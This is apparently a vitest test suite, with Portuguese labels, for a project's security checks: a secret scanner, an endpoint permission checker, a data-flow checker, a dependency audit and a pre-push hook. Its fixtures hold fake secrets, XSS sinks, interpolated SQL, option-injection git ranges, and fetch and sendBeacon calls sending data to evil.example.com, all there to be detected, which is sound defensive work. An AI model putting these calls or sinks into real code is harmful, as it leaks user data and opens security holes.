// Testes das verificações DevSecOps. Os "segredos" de exemplo são montados por concatenação para que
// o próprio check-doc-secrets não acuse este arquivo (nenhum valor aqui é credencial real).
import { execFileSync } from "node:child_process"
import { mkdtempSync, rmSync, symlinkSync, writeFileSync } from "node:fs"
import { tmpdir } from "node:os"
import { join, resolve } from "node:path"
import { afterAll, describe, expect, it, vi } from "vitest"
import { checkForbiddenTracked, parseAddedLines, rangeArgs, run as runSecrets, scanRange, scanText, VOTE_CODE_LIST_THRESHOLD, ALLOW_MARKER } from "./check-doc-secrets.mjs"
import { allowedMethods, checkAll, checkEndpoint, envNames, isFunctionFile, run as runGrants } from "./rpc-grants-check.mjs"
import { checkBundleConfig, checkClientSource, checkDataFlow, checkEnvExample, checkIgnored, checkPublicVoteCodes, checkServerSource, checkVoteHashes, gitIgnores, run as runDataApi } from "./data-api-check.mjs"
import { evaluateAudit } from "./check-deps-audit.mjs"
import { checkPushMatchesDisk, parsePushRefs, run as runPrePush, STEPS, summarize } from "./pre-push.mjs"
import { report, root, stripComments } from "./lib.mjs"

const rules = (findings) => findings.map((f) => f.rule)
const fake = (...parts) => parts.join("")

describe("check-doc-secrets", () => {
  it.each([
    ["google-api-key", fake("AIza", "Sy", "A".repeat(33))],
    ["github-token", fake("gh", "p_", "a".repeat(36))],
    ["aws-access-key", fake("AK", "IA", "ABCDEFGHIJKLMNOP")],
    ["private-key", fake("-----BEGIN RSA ", "PRIVATE KEY-----")],
    ["slack-token", fake("xo", "xb-", "1234567890-abc")],
    ["stripe-live-key", fake("sk", "_live_", "a".repeat(20))],
    ["llm-api-key", fake("sk", "-ant-", "a".repeat(40))],
    ["jwt", fake("ey", "JhbGciOiJIUzI1NiJ9", ".", "ey", "JzdWIiOiIxMjM0NTY3ODkwIn0", ".", "abcdefghijklmnop")],
    ["url-credentials", fake("https://", "user:", "senha123@", "exemplo.com/db")],
  ])("acusa %s", (rule, secret) => {
    expect(rules(scanText("x.md", `texto ${secret} texto`))).toContain(rule)
  })

  it("acusa variável de segredo preenchida, com o número da linha", () => {
    const findings = scanText(".env.example", fake("# comentário\nYOUTUBE_API_KEY=", "abcd1234efgh5678\n"))
    expect(findings).toEqual([expect.objectContaining({ rule: "secret-assignment", line: 2 })])
  })

  it.each(["YOUTUBE_API_KEY=", "YOUTUBE_API_KEY=<sua-chave>", "TOKEN=${TOKEN}", "API_KEY=changeme", "const apiKey = process.env.YOUTUBE_API_KEY"])(
    "não acusa placeholder: %s",
    (line) => expect(scanText("x", line)).toEqual([]),
  )

  it("variável vazia não pega o valor da linha seguinte (regressão do \\s*)", () => {
    expect(scanText(".env.example", "YOUTUBE_API_KEY=\nSITE_NAME=RevoCastAtleticaRevoada\n")).toEqual([])
  })

  it("libera só a regra nomeada no marcador da linha", () => {
    const key = fake("AIza", "B".repeat(35))
    expect(scanText("x.md", `${key} <!-- ${ALLOW_MARKER}:google-api-key -->`)).toEqual([])
    expect(rules(scanText("x.md", `${key} <!-- ${ALLOW_MARKER}:jwt -->`))).toEqual(["google-api-key"])
    expect(rules(scanText("x.md", `${key} <!-- ${ALLOW_MARKER} -->`))).toEqual(["google-api-key"])
  })

  it.each([
    ["const com token", fake("const API_TOKEN = \"abcd1234", "efgh5678ijkl\"")],
    ["JSON com nome entre aspas", fake("{\"YOUTUBE_API_KEY\": \"abcd1234", "efgh5678ijkl\"}")],
    ["item de lista Markdown", fake("- API_KEY=abcd1234", "efgh")],
    ["export no shell", fake("export DB_PASSWORD=minhasenha", "forte")],
  ])("acusa segredo em %s", (_case, line) => {
    expect(rules(scanText("x", line))).toEqual(["secret-assignment"])
  })

  it.each([
    "YOUTUBE_API_KEY: obrigatória no painel da Vercel",
    "  YOUTUBE_API_KEY: apiKeyFromEnv,",
    'const STORAGE_KEY = "revocast:voting:sessions:v2"',
    'const FAKE_KEY = "test-key-not-real"',
  ])("não acusa nome de chave que não é segredo: %s", (line) => {
    expect(scanText("x", line)).toEqual([])
  })

  it.each([
    ["anotação de tipo", fake('const API_KEY: string = "abcd1234', 'efgh5678ijkl"')],
    ["camelCase", fake('const youtubeToken = "abcd1234', 'efgh5678ijkl"')],
    ["objeto snake_case", fake('{ api_key: "abcd1234', 'efgh5678ijkl" }')],
    ["valor entre aspas com espaço", fake('DB_PASSWORD="minha senha ', 'forte 123"')],
    ["# grudado no valor", fake("PASSWORD=ab#cdef", "ghij")],
  ])("acusa segredo: %s", (_case, line) => {
    expect(rules(scanText("x", line))).toEqual(["secret-assignment"])
  })

  it("acusa Bearer e credencial em URL de banco", () => {
    expect(rules(scanText("x", fake('Authorization: "Bearer abcdefghij', 'klmnopqrstuv123"')))).toContain("bearer-token")
    expect(rules(scanText("x", fake("postgres://user:", "senha123@db.example.com/app")))).toContain("url-credentials")
  })

  it.each([
    "postgres://postgres:[YOUR-PASSWORD]@db.abc.supabase.co:5432/postgres",
    "postgresql://user:<senha>@host/db",
    "Authorization: Bearer SEU_TOKEN_DO_CRON_AQUI",
    "Authorization: Bearer process.env.CRON_SECRET",
    'const cacheKey = "section-hero-2024-banner1"',
    'const storageKey = "revocast-voting-v2-hashes"',
    '{ key: "section-hero-2024-banner" }',
    'const turkeyId = "abc123def456ghi789"',
    'export GITHUB_TOKEN="$(gh auth token)"',
    'CRON_SECRET="gere um valor aleatório"',
    "Authorization: Bearer SEU_TOKEN_2024_DO_CRON_AQUI",
    'API_TOKEN="$(cat /run/secrets/token1)"',
  ])("não acusa exemplo comum: %s", (line) => {
    expect(scanText("x", line)).toEqual([])
  })

  it("placeholder só vale exato: valor real que começa com example/your- é acusado", () => {
    expect(scanText("x", "API_KEY=example")).toEqual([])
    expect(scanText("x", "API_KEY=your-api-key")).toEqual([])
    expect(rules(scanText("x", fake("API_KEY=example_real_", "key_abc123456")))).toEqual(["secret-assignment"])
    expect(rules(scanText("x", fake("API_KEY=your-", "real-value-123456")))).toEqual(["secret-assignment"])
  })

  it("histórico: linha adicionada começando com '++' e caminho entre aspas", () => {
    const patch = ["commit:a1", "diff --git a/x.md b/x.md", "--- a/x.md", "+++ b/x.md", "@@ -0,0 +2 @@", "+++ conteúdo que parece cabeçalho", "+segunda",
      "diff --git \"a/caf\\303\\251.md\" \"b/caf\\303\\251.md\"", "--- /dev/null", "+++ \"b/caf\\303\\251.md\"", "@@ -0,0 +1 @@", "+nova"].join("\n")
    expect(parseAddedLines(patch)).toEqual([
      { commit: "a1", file: "x.md", lines: ["++ conteúdo que parece cabeçalho", "segunda"] },
      { commit: "a1", file: "caf\\303\\251.md", lines: ["nova"] },
    ])
  })

  it("histórico: separa as linhas adicionadas por commit e arquivo, ignorando remoções", () => {
    const patch = ["commit:abc123", "diff --git a/R.md b/R.md", "--- a/R.md", "+++ b/R.md", "@@ -1 +1 @@", "-velha", "+nova", " contexto",
      "commit:def456", "diff --git a/x b/x", "--- a/x", "+++ /dev/null", "-apagada"].join("\n")
    expect(parseAddedLines(patch)).toEqual([{ commit: "abc123", file: "R.md", lines: ["nova"] }])
  })

  it("histórico: só aceita intervalos seguros (nada que vire opção do git)", () => {
    expect(rangeArgs("abc123@new:origin")).toEqual(["abc123", "--not", "--remotes=origin/*"])
    expect(rangeArgs("abc123@all")).toEqual(["abc123"])
    expect(() => rangeArgs("abc123@new:--all")).toThrow("intervalo inválido")
    expect(rangeArgs("a1b2..c3d4")).toEqual(["a1b2..c3d4"])
    expect(() => rangeArgs("--output=/tmp/x")).toThrow("intervalo inválido")
    expect(() => rangeArgs("a..b c")).toThrow("intervalo inválido")
  })

  it(`acusa lista com ${VOTE_CODE_LIST_THRESHOLD}+ códigos de votação, mas não um exemplo isolado`, () => {
    const codes = ["ABCD", "BCDE", "CDEF", "DEFG", "EFGH"].map((part) => `RV-${part}-2345`) // montados em tempo de execução
    expect(rules(scanText("lista.txt", codes.join("\n")))).toEqual(["vote-code-list"])
    expect(scanText("README.md", "npm run vote-codes -- validate RV-ABCD-2345")).toEqual([])
  })

  it("acusa lista de códigos em minúsculas (o site aceita) e conta repetidos uma vez", () => {
    const codes = ["ABCD", "BCDE", "CDEF", "DEFG", "EFGH"].map((part) => `rv-${part.toLowerCase()}-2345`)
    expect(rules(scanText("lista.txt", codes.join("\n")))).toEqual(["vote-code-list"])
    expect(scanText("x.txt", ["RV-ABCD-2345", "rv-abcd-2345", "Rv-Abcd-2345", "RV-BCDE-2345"].join(" "))).toEqual([])
  })

  it("acusa .env e private/ versionados, mas não o .env.example", () => {
    expect(checkForbiddenTracked([".env", "app/.env.local", "private/vote-codes.txt", ".env.example", "src/env.ts"]).map((f) => f.file))
      .toEqual([".env", "app/.env.local", "private/vote-codes.txt"])
  })
})

describe("check-doc-secrets: histórico num repositório Git real", () => {
  const dir = mkdtempSync(join(tmpdir(), "devsecops-git-"))
  afterAll(() => rmSync(dir, { recursive: true, force: true }))
  const git = (...args) => execFileSync("git", ["-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false", ...args], { cwd: dir, encoding: "utf8", stdio: ["ignore", "pipe", "pipe"] }).trim()
  const key = fake("AIza", "R".repeat(35))
  git("init", "-q", "-b", "main")
  writeFileSync(join(dir, "README.md"), "base\n")
  git("add", "-A"); git("commit", "-qm", "base")
  const base = git("rev-parse", "HEAD")
  writeFileSync(join(dir, "README.md"), `base\n${key}\n`)
  git("commit", "-qam", "segredo")
  writeFileSync(join(dir, "README.md"), "base\n")
  git("commit", "-qam", "apaga")
  const tip = git("rev-parse", "HEAD")

  it("acha segredo adicionado e apagado depois (o arquivo atual está limpo)", () => {
    expect(rules(scanRange(`${base}..${tip}`, dir))).toEqual(["google-api-key"])
  })

  it("branch nova: commit que só está em OUTRO remoto continua sendo varrido", () => {
    git("update-ref", "refs/remotes/priv/main", tip)
    expect(rules(scanRange(`${tip}@new:pub`, dir))).toEqual(["google-api-key"])
    expect(scanRange(`${tip}@new:priv`, dir)).toEqual([])
  })

  it("acha segredo escrito na resolução de um merge", () => {
    git("checkout", "-qb", "lado", base)
    writeFileSync(join(dir, "lado.txt"), "lado\n")
    git("add", "-A"); git("commit", "-qm", "lado")
    git("checkout", "-q", "main")
    git("merge", "-q", "--no-ff", "--no-commit", "lado")
    writeFileSync(join(dir, "merge.txt"), `${key}\n`)
    git("add", "-A"); git("commit", "-qm", "merge")
    const merge = git("rev-parse", "HEAD")
    expect(scanRange(`${tip}..${merge}`, dir).map((f) => f.file)).toEqual([expect.stringMatching(/:merge\.txt$/)])
  })

  it("commit remoto desconhecido: erro sugere git fetch", () => {
    expect(() => scanRange(`${"9".repeat(40)}..${tip}`, dir)).toThrow("git fetch")
  })
})

describe("execução direta por symlink", () => {
  it("roda a verificação mesmo chamada por um caminho com symlink", () => {
    const dir = mkdtempSync(join(tmpdir(), "devsecops-link-"))
    try {
      symlinkSync(root, join(dir, "repo"))
      const out = execFileSync("node", [join(dir, "repo/scripts/devsecops/rpc-grants-check.mjs")], { cwd: root, encoding: "utf8" })
      expect(out).toContain("rpc:grants-check")
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })
})

describe("rpc:grants-check", () => {
  const goodHandler = `
    export default async function handler(request, response) {
      if (request.method !== "GET") { response.setHeader("Allow", "GET"); respond(response, 405, {}); return }
      const apiKey = process.env.YOUTUBE_API_KEY
      fetch(url + apiKey)
      respond(response, 502, { error: "Erro genérico." })
    }`
  const grant = { methods: ["GET"], access: "public", env: ["YOUTUBE_API_KEY"] }

  it("aprova handler que respeita a concessão", () => {
    expect(checkEndpoint("api/x.ts", goodHandler, grant)).toEqual([])
  })

  it("aceita método desestruturado e chave usada só para chamar a API", () => {
    const source = goodHandler.replace(`if (request.method !== "GET")`, `const { method } = request\n      if (method !== "GET")`)
    expect(checkEndpoint("api/x.ts", source, grant)).toEqual([])
  })

  it("só exige concessão de arquivo que a Vercel publica como função (inclui Python, Go e Ruby)", () => {
    expect(["api/a.ts", "api/x.test.ts", "api/_lib.ts", "api/x/_h.ts", "api/t.d.ts", "api/README.md", "api/d.json", "api/f.py", "api/g.go"].filter(isFunctionFile))
      .toEqual(["api/a.ts", "api/x.test.ts", "api/f.py", "api/g.go"])
    expect(rules(checkEndpoint("api/f.py", "def handler(): pass", grant))).toEqual(["unsupported-language"])
  })

  it("string com '*/*' ou '//' não esconde o resto do código (comentários removidos com cuidado)", () => {
    const tricky = goodHandler.replace("fetch(url + apiKey)", `fetch(url, { headers: { Accept: "*/*" } }); console.log(apiKey) /** helper */`)
    expect(rules(checkEndpoint("api/x.ts", tricky, grant))).toContain("secret-echo")
    expect(stripComments(`const a = "a //b"; real() // c`)).toBe(`const a = "a //b"; real()     `)
    expect(stripComments("const r = /\\/\\//g; y() // c")).toBe("const r = /\\/\\//g; y()     ")
    expect(stripComments("const t = `x ${ {a:1}.a } // não` ; z()")).toBe("const t = `x ${ {a:1}.a } // não` ; z()")
    expect(stripComments("const t = `a ${`b`} // x`; z() // c")).toBe("const t = `a ${`b`} // x`; z()     ")
    expect(stripComments("const t = `a \\` // x`; z() // c")).toBe("const t = `a \\` // x`; z()     ")
    expect(stripComments("x = <a>t</a>; y() /* c */")).toBe("x = <a>t</a>; y()        ")
    expect(stripComments('const t = `a ${ f("`") } b`; z() // c')).toBe('const t = `a ${ f("`") } b`; z()     ')
  })

  it("deduz métodos e variáveis de ambiente do código", () => {
    expect([...allowedMethods(`if (req.method === "POST") {}; if (request.method !== 'GET') {}`)]).toEqual(["POST", "GET"])
    expect([...envNames("process.env.A; process.env['B']; const { C, D: d } = process.env")]).toEqual(["A", "B", "C", "D"])
  })

  it.each([
    ["missing-grant", goodHandler, undefined],
    ["no-method-guard", goodHandler.replace(/request\.method !== "GET"/, "true"), grant],
    ["method-not-granted", goodHandler, { ...grant, methods: [] }],
    ["method-not-implemented", goodHandler, { ...grant, methods: ["GET", "POST"] }],
    ["no-allow-header", goodHandler.replace(`response.setHeader("Allow", "GET"); `, ""), grant],
    ["env-not-granted", goodHandler, { ...grant, env: [] }],
    ["cors-wildcard", goodHandler.replace("fetch(", `response.setHeader("Access-Control-Allow-Origin", "*"); fetch(`), grant],
    ["secret-echo", goodHandler.replace("fetch(url + apiKey)", "console.log(apiKey)"), grant],
    ["error-detail-leak", goodHandler.replace(`{ error: "Erro genérico." }`, "{ error: error.message }"), grant],
    ["unsupported-access", goodHandler, { ...grant, access: "authenticated" }],
    ["no-default-export", goodHandler.replace("export default ", ""), grant],
    ["secret-echo", goodHandler.replace("fetch(url + apiKey)", "respond(response, 200, {\n key: apiKey,\n })"), grant],
    ["secret-echo", goodHandler.replace("const apiKey = process.env.YOUTUBE_API_KEY", "const { YOUTUBE_API_KEY: k } = process.env").replace("fetch(url + apiKey)", "response.end(k)"), grant],
    ["env-not-granted", goodHandler.replace("fetch(url + apiKey)", "const env = process.env; const p = env.DB_PASSWORD"), grant],
    ["error-detail-leak", goodHandler.replace(`{ error: "Erro genérico." }`, "{ error: `${error}` }"), grant],
    ["cors-wildcard", goodHandler.replace("fetch(", `response.writeHead(200, { "Access-Control-Allow-Origin": "*" }); fetch(`), grant],
    ["no-method-guard", goodHandler.replace(/if \(request\.method !== "GET"\)/, '// if (request.method !== "GET")\n if (true)'), grant],
  ])("acusa %s", (rule, source, g) => {
    expect(rules(checkEndpoint("api/x.ts", source, g))).toContain(rule)
  })

  it("acusa concessão órfã e arquivo novo em api/ sem concessão (ex.: um teste deixado ali)", () => {
    const findings = checkAll(["api/x.ts", "api/x.test.ts"], { endpoints: { "api/x.ts": grant, "api/old.ts": grant } }, () => goodHandler)
    expect(findings.map((f) => [f.rule, f.message.includes("api/old.ts") ? "api/old.ts" : f.file])).toEqual([
      ["missing-grant", "api/x.test.ts"],
      ["stale-grant", "api/old.ts"],
    ])
  })
})

describe("data-api:check", () => {
  it.each([
    ["client-process-env", "const k = process.env.YOUTUBE_API_KEY"],
    ["client-env-not-exposed", "import.meta.env.YOUTUBE_API_KEY"],
    ["client-secret-env", "import.meta.env.VITE_API_SECRET"],
    ["xss-sink", "<div dangerouslySetInnerHTML={{ __html: x }} />"],
    ["xss-sink", "el.innerHTML = data"],
    ["xss-sink", "eval(code)"],
    ["xss-sink", "el.innerHTML += data"],
    ["xss-sink", "el.insertAdjacentHTML('beforeend', data)"],
    ["client-secret-env", "import.meta.env['VITE_API_SECRET']"],
    ["client-secret-env", "const { VITE_API_SECRET } = import.meta.env"],
    ["host-not-allowed", `fetch("https://evil.example.com/x")`],
    ["host-not-allowed", `fetch ("//evil.example.com/x")`],
    ["host-not-allowed", `navigator.sendBeacon("https://evil.example.com", data)`],
    ["host-dynamic", "fetch(`https://${host}/x`)"],
  ])("navegador: acusa %s", (rule, source) => {
    expect(rules(checkClientSource("src/x.ts", source))).toContain(rule)
  })

  it("navegador: aceita variáveis embutidas do Vite e VITE_ públicas", () => {
    expect(checkClientSource("src/x.ts", "import.meta.env.BASE_URL + import.meta.env.DEV + import.meta.env.VITE_SITE_NAME")).toEqual([])
  })

  it("navegador: link comum, window.open e new URL relativo não são acusados; === não é atribuição", () => {
    const source = `const a = "https://www.instagram.com/x"; if (el.innerHTML === y) {}; fetch("/api/episodes");
      window.open("https://www.youtube.com/watch?v=1"); const u = new URL("/api/x", location.origin)`
    expect(checkClientSource("src/x.ts", source)).toEqual([])
  })

  it("navegador: new URL absoluto guardado em variável e usado no fetch é acusado", () => {
    expect(rules(checkClientSource("src/x.ts", `const u = new URL("https://evil.example.com/collect"); fetch(u)`))).toEqual(["host-not-allowed"])
  })

  it("texto de interface com Delete/Update e interpolação não é SQL", () => {
    expect(checkDataFlow("src/x.ts", "const a = `Delete ${name}?`; const b = `Update ${n} votos`; const c = `Selecione ${x} from lista`")).toEqual([])
    expect(rules(checkDataFlow("api/x.ts", "q(`DELETE FROM votos WHERE id = ${id}`)"))).toEqual(["sql-interpolation"])
    expect(rules(checkDataFlow("api/x.ts", "q(`UPDATE public.users SET votes = ${n}`)"))).toEqual(["sql-interpolation"])
    expect(rules(checkDataFlow("api/x.ts", "q(`UPDATE ${t} SET a = 1`)"))).toEqual(["sql-interpolation"])
  })

  it("servidor: toda URL literal precisa ser de host aprovado, mesmo guardada em variável", () => {
    expect(rules(checkServerSource("api/x.ts", `const u = "https://evil.example.com"; fetch(u)`))).toEqual(["host-not-allowed"])
    expect(rules(checkServerSource("api/x.ts", "const u = `https://${host}/x`"))).toEqual(["host-dynamic"])
    expect(rules(checkServerSource("api/x.ts", `new URL("/x", "https://evil.example.com")`))).toEqual(["host-not-allowed"])
    expect(checkServerSource("api/x.ts", `new URL("https://www.googleapis.com/youtube/v3/channels") // https://evil.example.com`)).toEqual([])
  })

  it("vite.config: acusa define com process.env, envPrefix e loadEnv sem prefixo", () => {
    expect(rules(checkBundleConfig("vite.config.ts", `export default { define: { K: process.env.K }, envPrefix: "" }; loadEnv(mode, root, "")`)))
      .toEqual(["bundle-env-leak", "bundle-env-leak", "bundle-env-leak"])
    expect(checkBundleConfig("vite.config.ts", `export default defineConfig({ base: "./", plugins: [react()] })`)).toEqual([])
  })

  it("URL insegura: o log mostra só o host, nunca usuário e senha", () => {
    const [finding] = checkDataFlow("src/x.ts", fake('"http://user:', 'senha123@db.example.com/x"'))
    expect(finding.message).toBe("URL sem HTTPS para db.example.com")
  })

  it.each([
    ["insecure-url", `const u = "http://exemplo.com"`],
    ["sql-interpolation", "db.query(`SELECT * FROM votos WHERE id = ${id}`)"],
  ])("fluxo: acusa %s", (rule, source) => {
    expect(rules(checkDataFlow("api/x.ts", source))).toContain(rule)
  })

  it("fluxo: aceita host aprovado, chamada relativa, namespace SVG e localhost", () => {
    const source = `fetch("/api/episodes"); new URL("https://www.googleapis.com/youtube/v3/channels"); "http://www.w3.org/2000/svg"; "http://localhost:5173"`
    expect(checkDataFlow("src/x.ts", source)).toEqual([])
  })

  it(".env.example: acusa segredo preenchido e segredo com VITE_", () => {
    expect(rules(checkEnvExample("YOUTUBE_API_KEY=abc\nVITE_TOKEN=\nSITE_NAME=RevoCast"))).toEqual(["env-example-value", "client-secret-env"])
    expect(checkEnvExample("# opcional\nYOUTUBE_API_KEY=")).toEqual([])
    expect(checkEnvExample('YOUTUBE_API_KEY=""\nA_TOKEN= # preencher na Vercel')).toEqual([])
    expect(rules(checkEnvExample("export B_KEY=abc"))).toEqual(["env-example-value"])
  })

  it("hashes da votação: aceita só SHA-256 hexadecimal sem repetição", () => {
    const hash = "a".repeat(64)
    expect(checkVoteHashes(JSON.stringify([hash, "b".repeat(64)]))).toEqual([])
    expect(rules(checkVoteHashes(JSON.stringify(["RV-ABCD-2345"])))).toEqual(["vote-hashes-shape"])
    expect(rules(checkVoteHashes(JSON.stringify([hash, hash])))).toEqual(["vote-hashes-duplicate"])
    expect(rules(checkVoteHashes("{"))).toEqual(["vote-hashes-json"])
    expect(rules(checkVoteHashes("{}"))).toEqual(["vote-hashes-shape"])
  })

  it("public/: acusa código de votação em texto puro", () => {
    expect(rules(checkPublicVoteCodes("public/x.txt", "RV-ABCD-2345"))).toEqual(["public-vote-code"])
  })

  it(".gitignore: confere pelas regras reais do Git (negação com ! também conta)", () => {
    expect(checkIgnored(() => true)).toEqual([])
    expect(checkIgnored((path) => path !== ".env.local").map((f) => f.message)).toEqual([expect.stringContaining(".env.local")])
  })

  it(".gitignore deste repositório: git check-ignore confirma private/ e .env*", () => {
    expect(gitIgnores("private/vote-codes.txt")).toBe(true)
    expect(gitIgnores(".env.local")).toBe(true)
    expect(gitIgnores("src/app/App.tsx")).toBe(false)
  })
})

describe("check-deps-audit", () => {
  const audit = (counts, vulns = {}) => ({ metadata: { vulnerabilities: { info: 0, low: 0, moderate: 0, high: 0, critical: 0, ...counts } }, vulnerabilities: vulns })

  it("aprova sem vulnerabilidades altas ou críticas e avisa as moderadas", () => {
    const result = evaluateAudit(audit({ moderate: 1 }, { foo: { name: "foo", severity: "moderate" } }))
    expect(result.ok).toBe(true)
    expect(result.warnings).toEqual(["1 moderate: foo"])
  })

  it("reprova vulnerabilidade alta ou crítica, citando o pacote", () => {
    const result = evaluateAudit(audit({ high: 1, critical: 1 }, { a: { name: "a", severity: "high" }, b: { name: "b", severity: "critical" } }))
    expect(result.ok).toBe(false)
    expect(result.findings.map((f) => [f.rule, f.message.includes(f.rule === "vuln-high" ? "a" : "b")])).toEqual([["vuln-critical", true], ["vuln-high", true]])
  })

  it("reprova quando o npm audit não responde (sem rede ou registro fora do ar)", () => {
    expect(evaluateAudit({ error: { summary: "getaddrinfo ENOTFOUND" } })).toMatchObject({ ok: false, findings: [{ rule: "audit-unavailable" }] })
    expect(evaluateAudit(undefined).ok).toBe(false)
  })
})

describe("relatório", () => {
  it("não ter lido nada reprova (não é 'nenhum problema')", () => {
    vi.spyOn(console, "error").mockImplementation(() => {})
    vi.spyOn(console, "log").mockImplementation(() => {})
    expect(report("x", [], { checked: 0, minChecked: 1 })).toBe(1)
    expect(report("x", [], { checked: 3, minChecked: 1 })).toBe(0)
  })
})

describe("pre-push", () => {
  it("roda as verificações na ordem: estáticas, tipos, testes, build e auditoria", () => {
    expect(STEPS.map((s) => s.script)).toEqual(["check-doc-secrets", "rpc:grants-check", "data-api:check", "typecheck", "test", "build", "check-deps-audit"])
  })

  it("lê as refs do hook: branch existente, branch nova e remoção", () => {
    const zero = "0".repeat(40)
    const stdin = [`refs/heads/v3 ${"a".repeat(40)} refs/heads/v3 ${"b".repeat(40)}`, `refs/heads/nova ${"c".repeat(40)} refs/heads/nova ${zero}`, `(delete) ${zero} refs/heads/velha ${"d".repeat(40)}`, ""].join("\n")
    const { pushed, ranges } = parsePushRefs(stdin, "origin")
    expect(pushed.map((p) => p.localRef)).toEqual(["refs/heads/v3", "refs/heads/nova"])
    expect(ranges).toEqual([`${"b".repeat(40)}..${"a".repeat(40)}`, `${"c".repeat(40)}@new:origin`])
    expect(parsePushRefs(stdin, "https://example.com/repo.git").ranges[1]).toBe(`${"c".repeat(40)}@all`)
    ranges.forEach((r) => expect(() => rangeArgs(r)).not.toThrow())
  })

  it("modo hook: reprova pasta suja e envio de branch que não é o HEAD", () => {
    const pushed = [{ localRef: "refs/heads/outra", localSha: "f".repeat(40) }]
    expect(checkPushMatchesDisk({ pushed, status: " M README.md\n", head: "e".repeat(40), commitOf: (sha) => sha })).toHaveLength(2)
    expect(checkPushMatchesDisk({ pushed, status: "", head: "f".repeat(40), commitOf: (sha) => sha })).toEqual([])
  })

  it("modo hook: tag enviada para uma BRANCH segue as regras de branch", () => {
    const pushed = [{ localRef: "refs/tags/tt", localSha: "1".repeat(40), remoteRef: "refs/heads/other" }]
    expect(checkPushMatchesDisk({ pushed, status: " M x\n", head: "2".repeat(40), commitOf: (sha) => sha })).toHaveLength(2)
  })

  it("modo hook: tag num commit antigo não exige HEAD nem pasta limpa (só o histórico é varrido)", () => {
    const pushed = [{ localRef: "refs/tags/v0", localSha: "1".repeat(40), remoteRef: "refs/tags/v0" }]
    expect(checkPushMatchesDisk({ pushed, status: " M x\n", head: "2".repeat(40), commitOf: (sha) => sha })).toEqual([])
  })

  describe("run em modo hook (git e etapas injetados)", () => {
    const quiet = () => {
      vi.spyOn(console, "log").mockImplementation(() => {})
      vi.spyOn(console, "error").mockImplementation(() => {})
    }
    const head = "a".repeat(40)
    const fakeGit = (status = "") => (...args) => (args[0] === "status" ? status : args[1] === "HEAD" ? head : args[1].replace("^{commit}", ""))

    it("só remoção de branch: aprova sem rodar nada", () => {
      quiet()
      const runStep = vi.fn(() => 0)
      expect(runPrePush({ hook: true, stdin: `(delete) ${"0".repeat(40)} refs/heads/tmp ${"b".repeat(40)}\n`, remote: "origin", git: fakeGit(" M x"), runStep })).toBe(0)
      expect(runStep).not.toHaveBeenCalled()
    })

    it("stdin vazio (falha de leitura) reprova sem rodar nada", () => {
      quiet()
      const runStep = vi.fn(() => 0)
      expect(runPrePush({ hook: true, stdin: "", remote: "origin", git: fakeGit(), runStep })).toBe(1)
      expect(runStep).not.toHaveBeenCalled()
    })

    it("passa os intervalos ao check-doc-secrets e reprova se o escopo falhar", () => {
      quiet()
      const runStep = vi.fn(() => 0)
      const stdin = `refs/heads/v3 ${head} refs/heads/v3 ${"b".repeat(40)}\n`
      expect(runPrePush({ hook: true, stdin, remote: "origin", git: fakeGit(), runStep })).toBe(0)
      expect(runStep).toHaveBeenCalledWith("check-doc-secrets", ["--", "--range", `${"b".repeat(40)}..${head}`])
      expect(runStep).toHaveBeenCalledWith("typecheck", [])
      expect(runPrePush({ hook: true, stdin, remote: "origin", git: fakeGit("?? novo.txt"), runStep })).toBe(1)
    })
  })

  it("reprova se qualquer etapa falhar e lista quais", () => {
    const ok = summarize([{ script: "a", what: "", ok: true, ms: 1 }, { script: "b", what: "", ok: true, ms: 2 }])
    const bad = summarize([{ script: "a", what: "", ok: false, ms: 1 }, { script: "b", what: "", ok: true, ms: 2 }])
    expect(ok.ok).toBe(true)
    expect(bad.ok).toBe(false)
    expect(bad.text).toContain("reprovado: a.")
  })
})

describe("integração: o próprio repositório passa nas verificações locais", () => {
  // Pega, por exemplo, um teste novo com códigos de votação literais ou um endpoint novo sem concessão.
  it.each([
    ["check-doc-secrets", () => runSecrets([])],
    ["rpc:grants-check", runGrants],
    ["data-api:check", runDataApi],
  ])("%s", (_name, run) => {
    const errors = []
    vi.spyOn(console, "error").mockImplementation((line) => errors.push(line))
    vi.spyOn(console, "log").mockImplementation(() => {})
    expect(run(), errors.join("\n")).toBe(0)
  })
})
